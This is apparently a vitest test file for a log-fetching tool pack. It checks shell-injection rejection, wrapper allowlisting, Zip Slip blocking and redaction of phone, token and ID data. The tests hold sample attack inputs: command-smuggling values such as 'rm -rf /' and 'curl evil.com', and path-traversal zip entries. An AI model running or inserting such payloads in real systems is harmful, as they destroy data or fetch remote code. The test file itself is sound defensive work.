import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { execFile } from 'node:child_process';
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import { CapabilityManifestSchema } from '@wb/contracts/capability';
import { clientLogPack, createClientLogPack } from '../src/pack.js';
import {
  extractZipSafely,
  redactLogLine,
  runClientLogFetch,
  runClientLogSearch,
  runClientLogSlice,
  waitForClientLogJob,
  type ClientLogExecImpl,
} from '../src/tools.js';

const TMP_PREFIX = 'wb-dom2-test-';
const tmpDirs: string[] = [];
const SECRET_VALUE = 'secret-cookie-token-XYZ-998877';
let savedNativeEnv: string | undefined;

beforeEach(() => {
  savedNativeEnv = process.env.WB_NATIVE_ACCELERATION;
  process.env.WB_NATIVE_ACCELERATION = 'off';
});

afterEach(async () => {
  if (savedNativeEnv === undefined) delete process.env.WB_NATIVE_ACCELERATION;
  else process.env.WB_NATIVE_ACCELERATION = savedNativeEnv;
  delete process.env.WB_DOM2_TEST_TOKEN;

  while (tmpDirs.length) {
    const d = tmpDirs.pop()!;
    if (fs.existsSync(d)) {
      const real = fs.realpathSync(d);
      if (real.startsWith(fs.realpathSync(os.tmpdir()) + path.sep) && path.basename(real).startsWith(TMP_PREFIX)) {
        fs.rmSync(real, { recursive: true, force: true });
      }
    }
  }
});

function makeTmp(): string {
  const d = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), TMP_PREFIX)));
  tmpDirs.push(d);
  return d;
}

const CRC_TABLE = (() => {
  const table: number[] = [];
  for (let n = 0; n < 256; n += 1) {
    let c = n;
    for (let k = 0; k < 8; k += 1) c = c & 1 ? 0xedb88320 ^ (c >>> 1) : c >>> 1;
    table.push(c >>> 0);
  }
  return table;
})();

function crc32(buf: Buffer): number {
  let c = 0xffffffff;
  for (const b of buf) c = CRC_TABLE[(c ^ b) & 0xff] ^ (c >>> 8);
  return (c ^ 0xffffffff) >>> 0;
}

function buildStoredZip(entries: Array<{ name: string; content: string }>): Buffer {
  const locals: Buffer[] = [];
  const centrals: Buffer[] = [];
  let offset = 0;
  for (const e of entries) {
    const nameBuf = Buffer.from(e.name, 'utf8');
    const data = Buffer.from(e.content, 'utf8');
    const crc = crc32(data);
    const local = Buffer.alloc(30);
    local.writeUInt32LE(0x04034b50, 0);
    local.writeUInt16LE(20, 4);
    local.writeUInt16LE(0, 6);
    local.writeUInt16LE(0, 8);
    local.writeUInt32LE(crc, 14);
    local.writeUInt32LE(data.length, 18);
    local.writeUInt32LE(data.length, 22);
    local.writeUInt16LE(nameBuf.length, 26);
    local.writeUInt16LE(0, 28);

    const central = Buffer.alloc(46);
    central.writeUInt32LE(0x02014b50, 0);
    central.writeUInt16LE(20, 4);
    central.writeUInt16LE(20, 6);
    central.writeUInt16LE(0, 8);
    central.writeUInt16LE(0, 10);
    central.writeUInt32LE(crc, 16);
    central.writeUInt32LE(data.length, 20);
    central.writeUInt32LE(data.length, 24);
    central.writeUInt16LE(nameBuf.length, 28);
    central.writeUInt32LE(offset, 42);

    locals.push(local, nameBuf, data);
    centrals.push(central, nameBuf);
    offset += local.length + nameBuf.length + data.length;
  }
  const cdBuf = Buffer.concat(centrals);
  const eocd = Buffer.alloc(22);
  eocd.writeUInt32LE(0x06054b50, 0);
  eocd.writeUInt16LE(entries.length, 8);
  eocd.writeUInt16LE(entries.length, 10);
  eocd.writeUInt32LE(cdBuf.length, 12);
  eocd.writeUInt32LE(offset, 16);
  return Buffer.concat([...locals, cdBuf, eocd]);
}

function makeFakeWrapper(dir: string): { scriptPath: string; markerPath: string } {
  const scriptPath = path.join(dir, 'client-log-wrapper.sh');
  const markerPath = path.join(dir, 'wrapper-invocations.log');
  // Script resolves --out dir and drops a zip with both a normal log and a Zip Slip ../ attempt.
  const zipPath = path.join(dir, 'payload.zip');
  fs.writeFileSync(
    zipPath,
    buildStoredZip([
      {
        name: 'decoded/session.log',
        content: [
          'line 1 normal boot ok',
          'line 2 user phone 13800138000 logged in',
          'line 3 token=abcdef1234567890abcdef session=sessionXYZ123',
          'line 4 idcard 440106199001011234 verified',
          'line 5 ERROR NullPointerException in OrderPageViewController',
          'line 6 plain tail content',
        ].join('\n') + '\n',
      },
      { name: '../evil-escape.log', content: 'PWNED OUTSIDE ROOT' },
    ]),
  );

  const lines = [
    '#!/bin/sh',
    `echo "$@" >> "${markerPath}"`,
    'OUT=""',
    'PREV=""',
    'for a in "$@"; do',
    '  if [ "$PREV" = "--out" ]; then OUT="$a"; fi',
    '  PREV="$a"',
    'done',
    'mkdir -p "$OUT"',
    `cp "${zipPath}" "$OUT/payload.zip"`,
    'echo "fetch ok"',
    '',
  ].join('\n');
  fs.writeFileSync(scriptPath, lines, { mode: 0o755 });
  fs.chmodSync(scriptPath, 0o755);
  return { scriptPath, markerPath };
}

describe('M4-DOM-02 client-log pack', () => {
  it('pack loads without credentials or wrapper config and only fetch reports not configured', async () => {
    const manifest = CapabilityManifestSchema.parse(clientLogPack.manifest);
    expect(manifest.id).toBe('client-log');
    expect(manifest.mcpTools).toHaveLength(3);

    const localPack = createClientLogPack({ nativeDigestEnabled: false });
    const storage = new Map<string, unknown>();
    const handlers = new Map<string, (a: unknown, c?: unknown) => Promise<Record<string, unknown>>>();
    localPack.activate({
      config: () => ({}),
      scopedStorage: storage,
      registerTools: (tools: Array<{ name: string; handler: (a: unknown, c?: unknown) => Promise<Record<string, unknown>> }>) => {
        for (const t of tools) handlers.set(t.name, t.handler);
      },
    });
    expect([...handlers.keys()].sort()).toEqual(['client_log_fetch', 'client_log_search', 'client_log_slice']);
    const res = await handlers.get('client_log_fetch')!({ querySpec: { uid: '7198551', day: '20261229' } });
    expect(res.ok).toBe(false);
    expect(res.code).toBe('CREDENTIAL_NOT_CONFIGURED');
    await localPack.deactivate();
  });

  it('rejects shell injection payloads and non-whitelisted extra fields before touching wrapper or shell', async () => {
    const dir = makeTmp();
    const root = path.join(dir, 'logs');
    const { scriptPath, markerPath } = makeFakeWrapper(dir);
    process.env.WB_DOM2_TEST_TOKEN = SECRET_VALUE;

    const execSpy = vi.fn(async () => ({ exitCode: 0, stdout: '', stderr: '' }));
    const config = {
      wrapperScriptPath: scriptPath,
      allowedWrapperPaths: [scriptPath],
      secretRef: 'env:WB_DOM2_TEST_TOKEN',
      domainLogsRoot: root,
    };

    const badArgsList = [
      { querySpec: { uid: '7198551; rm -rf /tmp/x', day: '20261229' } },
      { querySpec: { uid: '7198551', day: '20261229', remarks: 'bug; touch /tmp/PWNED' } },
      { querySpec: { uid: '7198551', day: '20261229', command: 'rm -rf /' } },
      { querySpec: { uid: '7198551', day: '20261229; echo pwned' } },
      { querySpec: '7198551 && curl evil.com' },
      { querySpec: { uid: '7198551', day: '20261229' }, timeRange: '2026-12-29; rm -rf /' },
    ];
    for (const args of badArgsList) {
      const res = await runClientLogFetch(config, args, { execFileImpl: execSpy as unknown as ClientLogExecImpl });
      expect(res.ok, JSON.stringify(args)).toBe(false);
      expect(res.code).toBe('INVALID_ARGUMENTS');
    }
    expect(execSpy).not.toHaveBeenCalled();
    expect(fs.existsSync(markerPath)).toBe(false);
  });

  it('rejects wrapper outside allowedWrapperPaths whitelist without executing', async () => {
    const dir = makeTmp();
    const { scriptPath } = makeFakeWrapper(dir);
    process.env.WB_DOM2_TEST_TOKEN = SECRET_VALUE;
    const res = await runClientLogFetch({
      wrapperScriptPath: scriptPath,
      allowedWrapperPaths: ['/usr/bin/true'],
      secretRef: 'env:WB_DOM2_TEST_TOKEN',
      domainLogsRoot: path.join(dir, 'logs'),
    }, { querySpec: { uid: '7198551', day: '20261229' } });
    expect(res.ok).toBe(false);
    expect(res.code).toBe('WRAPPER_NOT_ALLOWED');
  });

  it('async fetch returns {jobId,status:"started"}, contains outputs under controlled root, blocks Zip Slip and redacts slices/search', async () => {
    const dir = makeTmp();
    const root = path.join(dir, 'domain-logs');
    const { scriptPath, markerPath } = makeFakeWrapper(dir);
    process.env.WB_DOM2_TEST_TOKEN = SECRET_VALUE;

    const execCalls: Array<{ program: string; args: string[]; envHasToken: boolean }> = [];
    const execImpl: ClientLogExecImpl = async (program, args, opts) => {
      execCalls.push({ program, args, envHasToken: opts.env.CLIENTLOG_TOKEN === SECRET_VALUE });
      return new Promise((resolve) => {
        execFile(program, args, { cwd: opts.cwd, env: opts.env as NodeJS.ProcessEnv, shell: false }, (err, stdout, stderr) => {
          resolve({ exitCode: err ? 1 : 0, stdout: String(stdout), stderr: String(stderr) });
        });
      });
    };

    const store = new Map<string, unknown>();
    const config = {
      wrapperScriptPath: scriptPath,
      allowedWrapperPaths: [scriptPath],
      secretRef: 'env:WB_DOM2_TEST_TOKEN',
      domainLogsRoot: root,
      nativeDigestEnabled: false,
    };

    const start = await runClientLogFetch(config, { querySpec: { uid: 7198551, day: '20261229', location: 'CN', client: 'ios' } }, { execFileImpl: execImpl }, store);
    expect(start).toEqual({ jobId: expect.any(String), status: 'started' });
    expect(Object.keys(start).sort()).toEqual(['jobId', 'status']);

    const job = await waitForClientLogJob(String(start.jobId));
    expect(job.status).toBe('succeeded');
    expect(job.artifacts.length).toBeGreaterThanOrEqual(1);
    expect(fs.existsSync(markerPath)).toBe(true);
    expect(execCalls).toHaveLength(1);
    expect(execCalls[0].envHasToken).toBe(true);
    expect(execCalls[0].args.join(' ')).not.toContain(SECRET_VALUE);

    const realRoot = fs.realpathSync(root);
    for (const a of job.artifacts) {
      const realF = fs.realpathSync(a.filePath);
      expect(realF.startsWith(realRoot + path.sep)).toBe(true);
      expect(job.runId).toBeTruthy();
    }
    expect(fs.existsSync(path.join(path.dirname(realRoot), 'evil-escape.log'))).toBe(false);
    expect(fs.existsSync(path.join(dir, 'evil-escape.log'))).toBe(false);
    expect(job.rejectedZipEntries).toContain('../evil-escape.log');

    const artifactId = job.artifacts[0].artifactId;
    const search = await runClientLogSearch(config, { logArtifactId: artifactId, pattern: 'phone|token|idcard' }, {}, store);
    expect(search.ok).toBe(true);
    expect(Number(search.matchCount)).toBe(3);
    const searchJson = JSON.stringify(search);
    expect(searchJson).not.toContain('13800138000');
    expect(searchJson).not.toContain('abcdef1234567890abcdef');
    expect(searchJson).not.toContain('440106199001011234');
    expect(searchJson).toContain('<PHONE>');
    expect(searchJson).not.toContain(SECRET_VALUE);

    const slice = await runClientLogSlice(config, { logArtifactId: artifactId, startLine: 1, lineCount: 6 }, {}, store);
    expect(slice.ok).toBe(true);
    expect(slice.lineCount).toBe(6);
    const sliceJson = JSON.stringify(slice);
    expect(sliceJson).not.toContain('13800138000');
    expect(sliceJson).not.toContain('abcdef1234567890abcdef');
    expect(sliceJson).not.toContain('440106199001011234');
    expect(String(slice.text)).toContain('NullPointerException');

    // Slice paging & max line window bounds
    const page1Small = await runClientLogSlice(config, { logArtifactId: artifactId, startLine: 1, lineCount: 2 }, {}, store);
    expect(page1Small.lineCount).toBe(2);
    expect(page1Small.hasMore).toBe(true);
    expect(page1Small.nextStartLine).toBe(3);

    const page2 = await runClientLogSlice(config, { logArtifactId: artifactId, startLine: 5, lineCount: 2 }, {}, store);
    expect(page2.lineCount).toBe(2);
    expect(page2.lines[0]).toContain('NullPointerException');
    expect(page2.hasMore).toBe(false);

    // Artifact outside controlled root is refused
    const outsideFile = path.join(dir, 'outside.log');
    fs.writeFileSync(outsideFile, 'token=shouldNotRead123');
    const outRead = await runClientLogSlice(config, { logArtifactId: outsideFile, startLine: 1, lineCount: 5 }, {}, store);
    expect(outRead.ok).toBe(false);
    expect(outRead.code).toBe('ARTIFACT_OUTSIDE_ROOT');
  });

  it('safeExtractZip blocks traversal entries directly and redactLogLine masks phone/token/idcard', () => {
    const dir = makeTmp();
    const zipFile = path.join(dir, 'evil.zip');
    fs.writeFileSync(zipFile, buildStoredZip([
      { name: '../../outside-a.log', content: 'bad' },
      { name: '/abs/path.log', content: 'bad2' },
      { name: 'ok/good.log', content: 'good' },
    ]));
    const dest = path.join(dir, 'dest');
    const r = extractZipSafely(zipFile, dest);
    expect(r.extractedFiles).toHaveLength(1);
    expect(r.rejectedEntries).toHaveLength(2);
    expect(fs.existsSync(path.join(dir, 'outside-a.log'))).toBe(false);
    expect(fs.existsSync(path.join(path.dirname(dir), 'outside-a.log'))).toBe(false);
    expect(fs.existsSync(path.join(dest, 'ok', 'good.log'))).toBe(true);

    expect(redactLogLine('phone 13912345678 token=secretVal999')).toBe('phone <PHONE> token=<redacted>');
  });
});
